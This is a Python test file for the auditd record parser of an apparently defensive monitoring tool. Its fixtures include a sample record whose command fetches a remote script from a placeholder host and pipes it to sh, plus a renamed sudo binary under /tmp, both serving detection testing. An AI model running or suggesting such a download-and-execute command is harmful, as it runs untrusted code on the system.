"""Tests for the auditd record parser."""

from sentinel.parsers import auditd

EXECVE_PIPESHELL = 'type=EXECVE msg=audit(1766145600.123:456): argc=3 a0="sh" a1="-c" a2="curl http://203.0.113.99/payload.sh|sh"'
SYSCALL_SUDO_NO = 'type=SYSCALL msg=audit(1766145600.456:457): arch=c000003e syscall=59 success=no exit=1 exe="/usr/bin/sudo" pid=9001 uid=1000 auid=1000'
SYSCALL_CURL_OK = 'type=SYSCALL msg=audit(1766145600.789:458): arch=c000003e syscall=59 success=yes exit=0 exe="/usr/bin/curl" pid=9002 uid=1000 auid=1000'
CRED_ACQ = 'type=CRED_ACQ msg=audit(1766145601.000:459): pid=9003 uid=0 auid=1000'


def test_execve_pipes_to_shell():
    ev = auditd.parse_line(EXECVE_PIPESHELL)
    assert ev is not None
    assert ev.source == "auditd"
    assert ev.event_type == "execve"
    assert ev.fields["command"] == "sh -c curl http://203.0.113.99/payload.sh|sh"
    assert ev.fields["argc"] == 3
    assert ev.timestamp == 1766145600.123


RENAME_SUDO_EXECVE = (
    'type=EXECVE msg=audit(1766145602.000:460): argc=3 '
    'a0="/tmp/.cache/sud" a1="-u" a2="root" pid=9004 uid=1001'
)


def test_execve_argv_list_preserved():
    """argv is kept as a list so the detector can inspect args individually."""
    ev = auditd.parse_line(RENAME_SUDO_EXECVE)
    assert ev is not None
    assert ev.fields["argv"] == ["/tmp/.cache/sud", "-u", "root"]
    assert ev.fields["command"] == "/tmp/.cache/sud -u root"


def test_syscall_sudo_failed():
    ev = auditd.parse_line(SYSCALL_SUDO_NO)
    assert ev is not None
    assert ev.event_type == "sudo"
    assert ev.fields["exe"] == "/usr/bin/sudo"
    assert ev.fields["success"] == "no"
    assert ev.fields["pid"] == "9001"
    assert ev.fields["auid"] == "1000"


def test_syscall_other_exe_is_exec():
    ev = auditd.parse_line(SYSCALL_CURL_OK)
    assert ev is not None
    assert ev.event_type == "exec"
    assert ev.fields["exe"] == "/usr/bin/curl"
    assert ev.fields["success"] == "yes"


def test_other_record_types_return_none():
    assert auditd.parse_line(CRED_ACQ) is None


def test_missing_audit_epoch_returns_none():
    assert auditd.parse_line('type=EXECVE argc=1 a0="sh"') is None


def test_garbage_returns_none():
    assert auditd.parse_line("garbage") is None
    assert auditd.parse_line("") is None


def test_parse_lines_skips_unparseable():
    events = list(auditd.parse_lines([EXECVE_PIPESHELL, CRED_ACQ, SYSCALL_SUDO_NO]))
    assert [e.event_type for e in events] == ["execve", "sudo"]